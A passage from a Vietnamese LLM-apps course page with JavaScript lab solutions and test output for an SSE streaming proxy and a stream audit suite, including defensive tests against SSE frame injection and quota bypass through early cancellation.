      if (!abortReason &amp;&amp; shutdownAbort.signal.aborted) abortReason = 'SERVER_SHUTDOWN';

      if (clientDisconnected) {
        // Client da ngat =&gt; khong ghi them, chi hach toan trong finally
      } else if (abortReason) {
        await writeSseWithTimeout(res, 'error', { code: abortReason }, config.slowWriteTimeoutMs);
      } else if (!sawTerminal) {
        await writeSseWithTimeout(res, 'error', { code: 'UPSTREAM_STREAM_INTERRUPTED' }, config.slowWriteTimeoutMs);
      } else {
        await writeSseWithTimeout(
          res,
          'done',
          { finishReason, usage: { inputTokens: knownInputTokens, outputTokens: finalOutputTokens } },
          config.slowWriteTimeoutMs
        );
      }
    } catch (err) {
      // Loi TRUOC headersSent =&gt; HTTP JSON chuan (giu Retry-After neu 429)
      if (!res.headersSent) {
        const status = err?.status ?? 502;
        const retryAfter = err?.headers?.get?.('retry-after') ?? err?.headers?.['retry-after'];
        if (retryAfter) res.setHeader('retry-after', String(retryAfter));
        return res.status(status).json({
          error: { code: status === 429 ? 'UPSTREAM_RATE_LIMIT' : 'UPSTREAM_ERROR', status },
        });
      }
      // Loi SAU headersSent (vd Anthropic nem APIUserAbortError khi huy/timeout)
      if (!clientDisconnected) {
        const code = timeoutSignal.aborted
          ? 'STREAM_TIMEOUT'
          : abortReason ?? (err instanceof Anthropic.APIUserAbortError ? 'STREAM_ABORTED' : 'STREAM_PROCESSING_FAILED');
        await writeSseWithTimeout(res, 'error', { code }, config.slowWriteTimeoutMs);
      }
    } finally {
      stopHeartbeat();
      guard.release(studentId);
      // Hach toan han muc TRONG finally: dong lo hong Cancel-to-Bypass-Quota
      if (upstreamStarted) {
        const billedIn = knownInputTokens || estTokens(message);
        const billedOut = finalOutputTokens || (streamedText.length &gt; 0 ? estTokens(streamedText) : 0);
        dailyQuotaUsed.set(studentId, (dailyQuotaUsed.get(studentId) ?? 0) + billedIn + billedOut);
      }
      if (res.headersSent &amp;&amp; !res.writableEnded) res.end();
    }
  });

  return { app, guard, dailyQuotaUsed, shutdownAbort, getActiveHeartbeats: () =&gt; activeHeartbeats };
}

// === PHAN KIEM THU CUC BO (Test harness tach rieng khoi AssistBodySchema production) ===
let pendingTestHook = null;
const consumeTestHook = () =&gt; {
  const h = pendingTestHook;
  pendingTestHook = null;
  return h;
};

const { app, guard, dailyQuotaUsed, shutdownAbort, getActiveHeartbeats } = createLabFlowApp({
  oa,
  an: anFast,
  config: CONFIG,
  testHarnessHook: consumeTestHook, // Production: bo dong nay (khong truyen hook)
});

const api = await new Promise((resolve) =&gt; {
  const s = app.listen(18923, '127.0.0.1', () =&gt; resolve(s));
});

// Ham client doc SSE an toan (TextDecoder stream:true + ho tro huy sau N delta)
async function readLabFlowSse(body, { abortAfterDeltas = Infinity, testHook = null } = {}) {
  pendingTestHook = testHook;
  const ac = new AbortController();
  const t0 = performance.now();
  const res = await fetch('http://127.0.0.1:18923/api/labflow/assist', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify(body),
    signal: ac.signal,
  });
  if (!res.ok || !res.headers.get('content-type')?.includes('text/event-stream')) {
    return {
      httpStatus: res.status,
      retryAfter: res.headers.get('retry-after'),
      json: await res.json(),
    };
  }
  const reader = res.body.getReader();
  const dec = new TextDecoder('utf-8');
  let buf = '';
  let text = '';
  let pings = 0;
  let status = 'completed';
  let uiError = null;
  let donePayload = null;
  let errorPayload = null;
  const deltaTimes = [];
  const counts = { meta: 0, delta: 0, done: 0, error: 0 };

  try {
    while (true) {
      const { value, done } = await reader.read();
      if (done) break;
      buf += dec.decode(value, { stream: true }).replace(/&#92;r&#92;n/g, '&#92;n');
      while (buf.includes('&#92;n&#92;n')) {
        const idx = buf.indexOf('&#92;n&#92;n');
        const frame = buf.slice(0, idx);
        buf = buf.slice(idx + 2);
        if (!frame.trim()) continue;
        if (frame.startsWith(':')) {
          pings++;
          continue;
        }
        let ev = 'message';
        const dataLines = [];
        for (const line of frame.split('&#92;n')) {
          if (line.startsWith('event:')) ev = line.slice(6).trim();
          else if (line.startsWith('data:')) dataLines.push(line.slice(5).trimStart());
        }
        const payload = JSON.parse(dataLines.join('&#92;n'));
        counts[ev] = (counts[ev] ?? 0) + 1;
        if (ev === 'delta') {
          deltaTimes.push(performance.now() - t0);
          text += payload.text;
          if (counts.delta &gt;= abortAfterDeltas) {
            status = 'stopped';
            ac.abort('USER_STOP');
            await reader.cancel().catch(() =&gt; {});
            break;
          }
        } else if (ev === 'done') {
          donePayload = payload;
        } else if (ev === 'error') {
          status = 'error';
          errorPayload = payload;
          uiError = payload.code;
        }
      }
      if (ac.signal.aborted) break;
    }
  } catch (e) {
    if (ac.signal.aborted) status = 'stopped';
    else {
      status = 'error';
      uiError = e.message;
    }
  } finally {
    reader.releaseLock();
  }
  const totalMs = Math.round(performance.now() - t0);
  const ttftMs = deltaTimes.length ? Math.round(deltaTimes[0]) : null;
  const spreadPct =
    deltaTimes.length &gt;= 2 &amp;&amp; totalMs &gt; 0
      ? Math.round(((deltaTimes.at(-1) - deltaTimes[0]) / totalMs) * 100)
      : 0;
  return { httpStatus: res.status, status, uiError, counts, pings, ttftMs, totalMs, spreadPct, text, donePayload, errorPayload };
}

try {
  // Case 1: OpenAI chat_stream binh thuong
  const c1 = await readLabFlowSse({ studentId: 'SE180101', mode: 'chat_stream', provider: 'openai', message: 'Hỏi giờ mở cửa B201' });
  console.log(
    &#96;[Case 1 - OpenAI SSE] HTTP=&#36;{c1.httpStatus} | events=&#36;{JSON.stringify(c1.counts)} | TTFT=&#36;{c1.ttftMs}ms | total=&#36;{c1.totalMs}ms | spread=&#36;{c1.spreadPct}% | usage=&#36;{JSON.stringify(c1.donePayload?.usage)} | keyLeaked=&#36;{c1.text.includes('sk-demo')}&#96;
  );

  // Case 2: Anthropic chat_stream + khoang im sau message_start =&gt; do : ping heartbeat (tiem qua testHook)
  const c2 = await readLabFlowSse(
    { studentId: 'SE180102', mode: 'chat_stream', provider: 'anthropic', message: 'Mượn máy chiếu C302' },
    { testHook: { anthropicClient: anSlow } }
  );
  console.log(
    &#96;[Case 2 - Anthropic SSE + post-header pings] HTTP=&#36;{c2.httpStatus} | pings=&#36;{c2.pings} | events=&#36;{JSON.stringify(c2.counts)} | TTFT=&#36;{c2.ttftMs}ms | usage=&#36;{JSON.stringify(c2.donePayload?.usage)}&#96;
  );

  // Case 3: 3-lane router (ghi so quota cho classify_sync + bat JSON hong tra 502) + Zod .strict() chan ca co test
  const c3Sync = await readLabFlowSse({ studentId: 'SE180103', mode: 'classify_sync', message: 'phan-loai đặt phòng B201' });
  const syncUsed = dailyQuotaUsed.get('SE180103');
  const c3BadJson = await readLabFlowSse({ studentId: 'SE180103', mode: 'classify_sync', message: 'phan-loai-hong' });
  const c3Bg = await readLabFlowSse({ studentId: 'SE180103', mode: 'nightly_digest', message: 'tạo bản tin sáng' });
  const callsBeforeStrict = srvFast.nhatKy.length;
  const c3Strict = await readLabFlowSse({ studentId: 'SE180103', mode: 'chat_stream', message: 'hi', bypassQuota: true, simulate429: true });
  console.log(
    &#96;[Case 3 - 3-lane + Zod strict] syncIntent=&#36;{c3Sync.json.result.intent} (stream=&#36;{c3Sync.json.stream}, used=&#36;{syncUsed}) | badJson=&#36;{c3BadJson.httpStatus}:&#36;{c3BadJson.json.error.code} | nightly=&#36;{c3Bg.httpStatus}:&#36;{c3Bg.json.error.code} | strict=&#36;{c3Strict.httpStatus}:&#36;{c3Strict.json.error.issue} (llmAdded=&#36;{srvFast.nhatKy.length - callsBeforeStrict})&#96;
  );

  // Case 4: Loi 429 TRUOC headersSent =&gt; tra HTTP 429 JSON + Retry-After (tiem qua testHook, khong qua req.body)
  const c4 = await readLabFlowSse(
    { studentId: 'SE180104', mode: 'chat_stream', provider: 'openai', message: 'test 429' },
    { testHook: { extraHeaders: { 'x-gia-loi': '429' } } }
  );
  console.log(
    &#96;[Case 4 - Pre-header 429] HTTP=&#36;{c4.httpStatus} | retryAfter=&#36;{c4.retryAfter} | code=&#36;{c4.json.error.code}&#96;
  );

  // Case 5: Chan SSE Frame Injection
  const c5 = await readLabFlowSse({ studentId: 'SE180105', mode: 'chat_stream', provider: 'openai', message: 'tiem-sse' });
  const forgedDone = c5.donePayload?.forged === true;
  console.log(
    &#96;[Case 5 - SSE Injection defense] doneEvents=&#36;{c5.counts.done} | forgedDone=&#36;{forgedDone} | keptNewlines=&#36;{c5.text.includes('&#92;n&#92;n')}&#96;
  );

  // Case 6: Huy giua chung tren ca OpenAI &amp; Anthropic (giu chu da nhan, uiError=null, llmAborted=true)
  const c6Oa = await readLabFlowSse(
    { studentId: 'SE180106', mode: 'chat_stream', provider: 'openai', message: 'dai' },
    { abortAfterDeltas: 5 }
  );
  await new Promise((r) =&gt; setTimeout(r, 80));
  const oaAborted = srvFast.nhatKy.at(-1).huy;
  const c6An = await readLabFlowSse(
    { studentId: 'SE180107', mode: 'chat_stream', provider: 'anthropic', message: 'dai' },
    { abortAfterDeltas: 5 }
  );
  await new Promise((r) =&gt; setTimeout(r, 80));
  const anAborted = srvFast.nhatKy.at(-1).huy;
  console.log(
    &#96;[Case 6 - Mid-stream cancel (2 SDKs)] OA: status=&#36;{c6Oa.status} uiError=&#36;{c6Oa.uiError} kept="&#36;{c6Oa.text.trim()}" llmAborted=&#36;{oaAborted} billed=&#36;{dailyQuotaUsed.get('SE180106')} | AN: status=&#36;{c6An.status} uiError=&#36;{c6An.uiError} llmAborted=&#36;{anAborted} billed=&#36;{dailyQuotaUsed.get('SE180107')}&#96;
  );

  // Case 7: Chong tan cong Cancel-to-Bypass-Quota (huy truoc done 5 luot lien tiep =&gt; luot 5 bi chan 429)
  const attackLog = [];
  for (let i = 1; i &lt;= 5; i++) {
    const r = await readLabFlowSse(
      { studentId: 'SE180999', mode: 'chat_stream', provider: 'openai', message: 'dai '.repeat(12) },
      { abortAfterDeltas: 8 }
    );
    await new Promise((r2) =&gt; setTimeout(r2, 50));
    attackLog.push(r.httpStatus === 429 ? &#96;#&#36;{i}:HTTP_429(&#36;{r.json.error.code})&#96; : &#96;#&#36;{i}:aborted(used=&#36;{dailyQuotaUsed.get('SE180999')})&#96;);
  }
  console.log(&#96;[Case 7 - Anti Cancel-to-Bypass-Quota] &#36;{attackLog.join(' -&gt; ')}&#96;);

  // Case 8: Admission Guard dong thoi + Hard timeout (tiem qua testHook) + maxChars guard + 0 ro ri tai nguyen
  const concurrent1 = readLabFlowSse({ studentId: 'SE180777', mode: 'chat_stream', provider: 'openai', message: 'dai' }, { abortAfterDeltas: 6 });
  await new Promise((r) =&gt; setTimeout(r, 45));
  const concurrent2 = await readLabFlowSse({ studentId: 'SE180777', mode: 'chat_stream', provider: 'openai', message: 'hi' });
  await concurrent1;
  await new Promise((r) =&gt; setTimeout(r, 60));

  const c8Timeout = await readLabFlowSse(
    { studentId: 'SE180108', mode: 'chat_stream', provider: 'openai', message: 'dai' },
    { testHook: { hardTimeoutMs: 110 } }
  );
  await new Promise((r) =&gt; setTimeout(r, 60));
  const timeoutLlmAborted = srvFast.nhatKy.at(-1).huy;

  const c8MaxChars = await readLabFlowSse({
    studentId: 'SE180109',
    mode: 'chat_stream',
    provider: 'openai',
    message: 'vuot-maxchars',
  });
  await new Promise((r) =&gt; setTimeout(r, 60));
  const maxCharsLlmAborted = srvFast.nhatKy.at(-1).huy;

  console.log(
    &#96;[Case 8 - Admission + Timeout + maxChars] secondStream=&#36;{concurrent2.httpStatus}:&#36;{concurrent2.json.error.code} | timeout=&#36;{c8Timeout.errorPayload?.code}(llmAborted=&#36;{timeoutLlmAborted}) | maxChars=&#36;{c8MaxChars.errorPayload?.code}(kept=&#36;{c8MaxChars.text.length}&lt;=&#36;{CONFIG.maxChars},llmAborted=&#36;{maxCharsLlmAborted}) | activeStreams=&#36;{guard.activeGlobal} | activeHeartbeats=&#36;{getActiveHeartbeats()}&#96;
  );
} finally {
  shutdownAbort.abort();
  await new Promise((r) =&gt; {
    api.closeAllConnections?.();
    api.close(r);
  });
  await new Promise((r) =&gt; {
    srvSlowPrefill.closeAllConnections?.();
    srvSlowPrefill.close(r);
  });
  await srvFast.dong();
}</code></pre>

<p>Output chạy thật của <code>node chay/llm-3-5-lab/02-giai-labflow-sprint3.mjs</code> (một lần chạy trên máy soạn macOS arm64, Node v26.8.1):</p>
<div class="out">[Case 1 - OpenAI SSE] HTTP=200 | events={"meta":1,"delta":15,"done":1,"error":0} | TTFT=59ms | total=265ms | spread=72% | usage={"inputTokens":5,"outputTokens":18} | keyLeaked=false
[Case 2 - Anthropic SSE + post-header pings] HTTP=200 | pings=3 | events={"meta":1,"delta":16,"done":1,"error":0} | TTFT=236ms | usage={"inputTokens":14,"outputTokens":19}
[Case 3 - 3-lane + Zod strict] syncIntent=DAT_PHONG (stream=false, used=15) | badJson=502:INVALID_MODEL_OUTPUT | nightly=503:BACKGROUND_AI_DISABLED | strict=400:unrecognized_keys (llmAdded=0)
[Case 4 - Pre-header 429] HTTP=429 | retryAfter=1 | code=UPSTREAM_RATE_LIMIT
[Case 5 - SSE Injection defense] doneEvents=1 | forgedDone=false | keptNewlines=true
[Case 6 - Mid-stream cancel (2 SDKs)] OA: status=stopped uiError=null kept="bước_1 bước_2 bước_3 bước_4 bước_5" llmAborted=true billed=10 | AN: status=stopped uiError=null llmAborted=true billed=10
[Case 7 - Anti Cancel-to-Bypass-Quota] #1:aborted(used=26) -&gt; #2:aborted(used=52) -&gt; #3:aborted(used=78) -&gt; #4:aborted(used=104) -&gt; #5:HTTP_429(DAILY_QUOTA_EXCEEDED)
[Case 8 - Admission + Timeout + maxChars] secondStream=429:TOO_MANY_USER_STREAMS | timeout=STREAM_TIMEOUT(llmAborted=true) | maxChars=MAX_CHARS_EXCEEDED(kept=140&lt;=140,llmAborted=true) | activeStreams=0 | activeHeartbeats=0</div>

<div class="callout warn"><p><strong>Đọc kỹ con số &amp; đánh đổi kiến trúc trong Phần 1:</strong></p><ul>
  <li><strong>Con số <code>billed=10</code> (Case 6) và <code>used=26/52/78/104</code> (Case 7) từ đâu ra?</strong> Máy chủ giả và hàm dự phòng <code>estTokens()</code> chỉ ước lượng <code>≈ ký tự / 4</code> (<code>Math.ceil(chars / 4)</code>). Ở Case 6: input <code>"dai"</code> (3 ký tự → <code>1</code> token) + 5 delta đã stream (<code>"bước_1 ... bước_5 "</code> = 35 ký tự → <code>9</code> token) = <code>10</code> token. Ở Case 7: input <code>"dai ".repeat(12)</code> (48 ký tự → <code>12</code> token) + 8 delta (56 ký tự → <code>14</code> token) = <code>26</code> token mỗi lượt; sau 4 lượt <code>used=104</code> vượt trần <code>dailyTokenCap=100</code> nên lượt <code>#5</code> bị chặn HTTP <code>429</code>. Trên API thật, tokenizer của từng model sẽ cho số khác — hãy luôn ưu tiên lấy từ trường <code>usage</code> nhà cung cấp trả về, chỉ dùng ước lượng khi huỷ sớm không có <code>usage</code> cuối.</li>
  <li><strong>Giới hạn &amp; đánh đổi của nhịp tim <code>: ping</code> với Cloudflare 524:</strong> Vì Phần 1 chờ mở kết nối upstream (<code>await create()</code> / <code>await s.withResponse()</code>) <em>trước</em> khi gọi <code>res.flushHeaders()</code> và bật <code>: ping</code>, lỗi <code>429</code> trước header vẫn trả HTTP <code>429</code> JSON + <code>Retry-After</code> sạch — <strong>nhưng</strong> <code>: ping</code> chỉ chạy <em>sau</em> khi upstream đã trả header HTTP 200 (chú ý <code>srvSlowPrefill</code> gửi HTTP 200 + <code>message_start</code> ngay rồi mới nghỉ 230 ms). Nếu upstream im lặng quá 125 giây (mức mặc định) <em>trước khi trả header</em>, Cloudflare vẫn cắt 524. Muốn chống cả khoảng im trước header, bạn phải chấp nhận đánh đổi ngược lại: gọi <code>res.flushHeaders()</code> và bật <code>: ping</code> <em>trước</em> khi mở upstream, khi đó lỗi <code>429</code>/<code>401</code> buộc phải gửi dạng <code>event: error</code> trong SSE thay vì HTTP 429 + <code>Retry-After</code>. Ngoài ra, nhịp tim ở đây dùng kiểu theo độ im lặng (<code>lastWriteAt</code>) và chạy tới tận <code>finally</code> chứ không tắt hẳn sau delta đầu, nên che được cả khoảng im giữa luồng (ví dụ model đang thinking hoặc gọi tool).</li>
  <li><strong>Tách sạch cờ kiểm thử khỏi Zod production:</strong> <code>AssistBodySchema</code> chỉ chứa đúng 4 trường production — các cờ <code>simulate429</code>, <code>slowPrefill</code>, <code>customHardTimeoutMs</code> không bao giờ nằm trong schema hay body từ client, mà chỉ được bơm qua <code>testHarnessHook</code> của bộ kiểm thử (hoặc chỉ bật khi <code>NODE_ENV === 'test'</code>). Nhờ vậy cửa Zod <code>.strict()</code> chặn ngay client tự bơm <code>simulate429</code> hay sửa <code>hardTimeoutMs</code> trên production.</li>
  <li><strong>Cộng sổ &amp; bắt JSON hỏng cho <code>classify_sync</code>:</strong> Cả <code>classify_sync</code> lẫn <code>chat_stream</code> đều dùng chung sổ hạn mức ngày, và <code>JSON.parse()</code> được bọc <code>try/catch</code> trả HTTP <code>502 INVALID_MODEL_OUTPUT</code> thay vì để văng HTTP 500; bài toán ép model trả JSON đúng cấu trúc sẽ được giải triệt để bằng JSON Schema ở <a href="/courses/llm-apps/learn?lessonSlug=llm-4-1-vi-sao-structured">Chương 4</a>.</li>
</ul></div>

<h4>Phần 2: Bộ Kiểm Toán Luồng 4 phép kiểm tự động (Parser UTF-8, StreamAccumulator, Proxy Buffering &amp; Chống đua lượt)</h4>
<pre><code class="language-javascript">// chay/llm-3-5-lab/03-giai-stream-audit-suite.mjs
// LOI GIAI THAM KHAO PHAN 2: Bo Kiem Toan Luong (Stream Audit Suite) — 4 phep kiem CI cho Chuong 3
// Audit A: Parser SSE chiu cat goi 7B &amp; 1B tren UTF-8 tieng Viet (Bai 3.2)
// Audit B: May trang thai StreamAccumulator (COMPLETED / TRUNCATED / INCOMPLETE / GUARD_ABORTED) (Bai 3.2)
// Audit C: May do "Stream gia" tren proxy Node mo phong (co dem vs khong dem vs Direct; KHONG phai nginx that) (Bai 3.1 &amp; 3.3)
// Audit D: Chan race 2 luot de nhau bang turnId (Bai 3.1 &amp; 3.4)
import http from 'node:http';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const safetyTimer = setTimeout(() =&gt; process.exit(1), 15000);
safetyTimer.unref();

const viSample = 'Phòng B201 mở cửa từ 07:00 đến 21:00 — ưu tiên đồ án SWP391!';
const longReply = Array.from({ length: 24 }, (_, i) =&gt; &#96;từ_&#36;{i + 1}&#96;).join(' ');

const srvLlm = await batLlmGia({
  port: 18925,
  kichBan: {
    treDauMs: 35,
    treMs: 14,
    traLoi: (msgs) =&gt; {
      const u = [...msgs].reverse().find((m) =&gt; m.role === 'user')?.content ?? '';
      if (u.includes('turn1')) return Array.from({ length: 25 }, (_, i) =&gt; &#96;A101_&#36;{i + 1}&#96;).join(' ');
      if (u.includes('turn2')) return 'Phòng B201 còn trống ca chiều.';
      if (u.includes('cat-ngan')) return 'Phòng B201 mở cửa từ 07:00 đến 21:00, nhớ mang thẻ sinh viên FPTU khi nhận chìa khoá.';
      if (u.includes('dai')) return longReply;
      return viSample;
    },
  },
});

// --- Audit A: Parser SSE chuan WHATWG chiu cat goi bat ky (1B, 7B) ---
function createSseFrameParser({ maxBufferBytes = 64 * 1024, onEvent, onComment }) {
  const dec = new TextDecoder('utf-8');
  let buffer = '';
  const feed = (chunkBytes) =&gt; {
    buffer += dec.decode(chunkBytes, { stream: true }).replace(/&#92;r&#92;n/g, '&#92;n');
    if (Buffer.byteLength(buffer, 'utf8') &gt; maxBufferBytes) throw new Error('SSE_BUFFER_OVERFLOW');
    let idx;
    while ((idx = buffer.indexOf('&#92;n&#92;n')) !== -1) {
      const rawFrame = buffer.slice(0, idx);
      buffer = buffer.slice(idx + 2);
      if (!rawFrame.trim()) continue;
      if (rawFrame.startsWith(':')) {
        onComment?.(rawFrame.slice(1).trim());
        continue;
      }
      let event = 'message';
      const dataLines = [];
      for (const line of rawFrame.split('&#92;n')) {
        if (line.startsWith(':')) continue;
        if (line.startsWith('event:')) event = line.slice(6).trim();
        else if (line.startsWith('data:')) dataLines.push(line.slice(5).replace(/^ /, ''));
      }
      if (dataLines.length) onEvent({ event, data: dataLines.join('&#92;n') });
    }
  };
  const flush = () =&gt; {
    const tail = dec.decode();
    if (tail) buffer += tail;
  };
  return { feed, flush };
}

function testSlicedSse(fullBuf, sliceBytes) {
  let text = '';
  let events = 0;
  let sawDone = false;
  let parseErrors = 0;
  const parser = createSseFrameParser({
    onEvent: ({ data }) =&gt; {
      events++;
      if (data === '[DONE]') {
        sawDone = true;
        return;
      }
      try {
        text += JSON.parse(data).choices?.[0]?.delta?.content ?? '';
      } catch {
        parseErrors++;
      }
    },
  });
  for (let i = 0; i &lt; fullBuf.length; i += sliceBytes) parser.feed(fullBuf.subarray(i, i + sliceBytes));
  parser.flush();
  return {
    sliceBytes,
    chunks: Math.ceil(fullBuf.length / sliceBytes),
    events,
    sawDone,
    parseErrors,
    utf8Corrupted: text.includes('&#92;uFFFD'),
    exactMatch: text === viSample,
  };
}

// --- Audit B: May trang thai StreamAccumulator ---
async function runStreamAccumulator(url, body, { maxChars = 500 } = {}) {
  const ac = new AbortController();
  const res = await fetch(url, {
    method: 'POST',
    headers: { 'content-type': 'application/json', authorization: 'Bearer sk-demo' },
    body: JSON.stringify(body),
    signal: ac.signal,
  });
  let text = '';
  let finishReason = null;
  let sawDone = false;
  let status = 'INCOMPLETE_STREAM';
  const parser = createSseFrameParser({
    onEvent: ({ data }) =&gt; {
      if (data === '[DONE]') {
        sawDone = true;
        return;
      }
      const parsed = JSON.parse(data);
      const ch = parsed.choices?.[0];
      const d = ch?.delta?.content ?? '';
      if (d) {
        if (text.length + d.length &gt; maxChars) {
          status = 'GUARD_ABORTED';
          ac.abort('MAX_CHARS');
          return;
        }
        text += d;
      }
      if (ch?.finish_reason) finishReason = ch.finish_reason;
    },
  });
  try {
    for await (const chunk of res.body) {
      parser.feed(chunk);
      if (ac.signal.aborted) break;
    }
    parser.flush();
  } catch {
    // AbortError do maxChars hoac TCP dut
  }
  if (status !== 'GUARD_ABORTED') {
    if (sawDone &amp;&amp; finishReason === 'stop') status = 'COMPLETED';
    else if (sawDone &amp;&amp; finishReason === 'length') status = 'TRUNCATED_MAX_TOKENS';
    else status = 'INCOMPLETE_STREAM';
  }
  return { status, saveToHistory: status === 'COMPLETED', finishReason, sawDone, chars: text.length };
}

// May chu gia cat TCP giua luong (thieu finish_reason va [DONE]) cho Audit B
const srvDropTcp = http.createServer(async (_req, res) =&gt; {
  res.writeHead(200, { 'content-type': 'text/event-stream; charset=utf-8' });
  res.write(&#96;data: &#36;{JSON.stringify({ choices: [{ delta: { content: 'Phòng B201 ' }, finish_reason: null }] })}&#92;n&#92;n&#96;);
  await new Promise((r) =&gt; setTimeout(r, 15));
  res.write(&#96;data: &#36;{JSON.stringify({ choices: [{ delta: { content: 'đang mở' }, finish_reason: null }] })}&#92;n&#92;n&#96;);
  // Dong ngay khong gui finish_reason hay [DONE]
  res.end();
});
await new Promise((r) =&gt; srvDropTcp.listen(18926, '127.0.0.1', r));

// Proxy Node mo phong cho Audit C (KHONG phai nginx that):
// Chon co dem hay khong theo URL (/proxy-buffer-on vs /proxy-no-buffer) chi de chung minh cach do Spread%,
// KHONG chung minh nginx ton trong header X-Accel-Buffering (can tu kiem bang curl -N qua nginx that).
const srvProxy = http.createServer(async (req, res) =&gt; {
  const simNoBuffer = req.url === '/proxy-no-buffer';
  const up = await fetch(&#96;&#36;{srvLlm.baseURLOpenAI}/chat/completions&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', authorization: 'Bearer sk-demo' },
    body: JSON.stringify({ model: 'MODEL_TOT', stream: true, messages: [{ role: 'user', content: 'dai' }] }),
  });
  res.writeHead(200, {
    'content-type': 'text/event-stream; charset=utf-8',
    'x-accel-buffering': simNoBuffer ? 'no' : 'yes',
  });
  if (!simNoBuffer) {
    // Mo phong proxy gom het vao RAM roi moi xa mot cuc
    const all = Buffer.from(await up.arrayBuffer());
    res.end(all);
  } else {
    res.flushHeaders();
    for await (const ch of up.body) res.write(ch);
    res.end();
  }
});
await new Promise((r) =&gt; srvProxy.listen(18927, '127.0.0.1', r));

async function measureStreamingRoute(url, body) {
  const t0 = performance.now();
  const res = await fetch(url, body ? { method: 'POST', headers: { 'content-type': 'application/json', authorization: 'Bearer sk-demo' }, body: JSON.stringify(body) } : {});
  const times = [];
  const parser = createSseFrameParser({
    onEvent: ({ data }) =&gt; {
      if (data === '[DONE]') return;
      const d = JSON.parse(data).choices?.[0]?.delta?.content;
      if (d) times.push(performance.now() - t0);
    },
  });
  for await (const ch of res.body) parser.feed(ch);
  parser.flush();
  const totalMs = Math.round(performance.now() - t0);
  const firstMs = Math.round(times[0] ?? totalMs);
  const spreadPct = times.length &gt;= 2 &amp;&amp; totalMs &gt; 0 ? Math.round(((times.at(-1) - times[0]) / totalMs) * 100) : 0;
  const verdict = spreadPct &gt;= 40 ? 'REAL_STREAMING' : 'FAKE_OR_BUFFERED_STREAM';
  return { firstMs, totalMs, deltas: times.length, spreadPct, verdict };
}

const checks = [];
try {
  // === AUDIT A ===
  const rawRes = await fetch(&#96;&#36;{srvLlm.baseURLOpenAI}/chat/completions&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', authorization: 'Bearer sk-demo' },
    body: JSON.stringify({ model: 'MODEL_TOT', stream: true, messages: [{ role: 'user', content: 'vi' }] }),
  });
  const fullBuf = Buffer.from(await rawRes.arrayBuffer());
  const s7 = testSlicedSse(fullBuf, 7);
  const s1 = testSlicedSse(fullBuf, 1);
  const passA = s7.exactMatch &amp;&amp; s1.exactMatch &amp;&amp; !s7.utf8Corrupted &amp;&amp; !s1.utf8Corrupted &amp;&amp; s7.parseErrors === 0 &amp;&amp; s1.parseErrors === 0;
  checks.push(['Audit A (UTF-8 7B &amp; 1B SSE Parser)', passA]);
  console.log(
    &#96;[Audit A] 7B(&#36;{s7.chunks} chunks): exact=&#36;{s7.exactMatch} err=&#36;{s7.parseErrors} | 1B(&#36;{s1.chunks} chunks): exact=&#36;{s1.exactMatch} err=&#36;{s1.parseErrors} =&gt; &#36;{passA ? '[PASS]' : '[FAIL]'}&#96;
  );

  // === AUDIT B ===
  const b1 = await runStreamAccumulator(&#96;&#36;{srvLlm.baseURLOpenAI}/chat/completions&#96;, {
    model: 'MODEL_TOT',
    stream: true,
    messages: [{ role: 'user', content: 'vi' }],
  });
  const b2 = await runStreamAccumulator(&#96;&#36;{srvLlm.baseURLOpenAI}/chat/completions&#96;, {
    model: 'MODEL_TOT',
    stream: true,
    max_tokens: 8,
    messages: [{ role: 'user', content: 'cat-ngan' }],
  });
  const b3 = await runStreamAccumulator('http://127.0.0.1:18926/drop', {});
  const b4 = await runStreamAccumulator(
    &#96;&#36;{srvLlm.baseURLOpenAI}/chat/completions&#96;,
    { model: 'MODEL_TOT', stream: true, messages: [{ role: 'user', content: 'dai' }] },
    { maxChars: 35 }
  );
  const passB =
    b1.status === 'COMPLETED' &amp;&amp;
    b1.saveToHistory &amp;&amp;
    b2.status === 'TRUNCATED_MAX_TOKENS' &amp;&amp;
    !b2.saveToHistory &amp;&amp;
    b3.status === 'INCOMPLETE_STREAM' &amp;&amp;
    !b3.saveToHistory &amp;&amp;
    b4.status === 'GUARD_ABORTED' &amp;&amp;
    !b4.saveToHistory;
  checks.push(['Audit B (StreamAccumulator 4 states)', passB]);
  console.log(
    &#96;[Audit B] normal=&#36;{b1.status}(save=&#36;{b1.saveToHistory}) | cut=&#36;{b2.status}(save=&#36;{b2.saveToHistory}) | drop=&#36;{b3.status}(save=&#36;{b3.saveToHistory}) | guard=&#36;{b4.status}(save=&#36;{b4.saveToHistory}) =&gt; &#36;{passB ? '[PASS]' : '[FAIL]'}&#96;
  );

  // === AUDIT C ===
  const cBufOn = await measureStreamingRoute('http://127.0.0.1:18927/proxy-buffer-on');
  const cNoBuf = await measureStreamingRoute('http://127.0.0.1:18927/proxy-no-buffer');
  const cDirect = await measureStreamingRoute(&#96;&#36;{srvLlm.baseURLOpenAI}/chat/completions&#96;, {
    model: 'MODEL_TOT',
    stream: true,
    messages: [{ role: 'user', content: 'dai' }],
  });
  const passC =
    cBufOn.verdict === 'FAKE_OR_BUFFERED_STREAM' &amp;&amp;
    cNoBuf.verdict === 'REAL_STREAMING' &amp;&amp;
    cDirect.verdict === 'REAL_STREAMING';
  checks.push(['Audit C (Fake-Stream &amp; Proxy Buffering)', passC]);
  console.log(
    &#96;[Audit C] SimBufferON: first=&#36;{cBufOn.firstMs}ms spread=&#36;{cBufOn.spreadPct}% (&#36;{cBufOn.verdict}) | SimNoBuffer: first=&#36;{cNoBuf.firstMs}ms spread=&#36;{cNoBuf.spreadPct}% (&#36;{cNoBuf.verdict}) | Direct: first=&#36;{cDirect.firstMs}ms spread=&#36;{cDirect.spreadPct}% (&#36;{cDirect.verdict}) =&gt; &#36;{passC ? '[PASS]' : '[FAIL]'}&#96;
  );

  // === AUDIT D: turnId race guard (Turn 2 de len Turn 1) ===
  let activeTurnId = 0;
  let activeAc = null;
  let uiText = '';
  const startTurn = async (prompt) =&gt; {
    activeAc?.abort('SUPERSEDED');
    const myTurn = ++activeTurnId;
    const ac = new AbortController();
    activeAc = ac;
    uiText = '';
    try {
      const res = await fetch(&#96;&#36;{srvLlm.baseURLOpenAI}/chat/completions&#96;, {
        method: 'POST',
        headers: { 'content-type': 'application/json', authorization: 'Bearer sk-demo' },
        body: JSON.stringify({ model: 'MODEL_TOT', stream: true, messages: [{ role: 'user', content: prompt }] }),
        signal: ac.signal,
      });
      const parser = createSseFrameParser({
        onEvent: ({ data }) =&gt; {
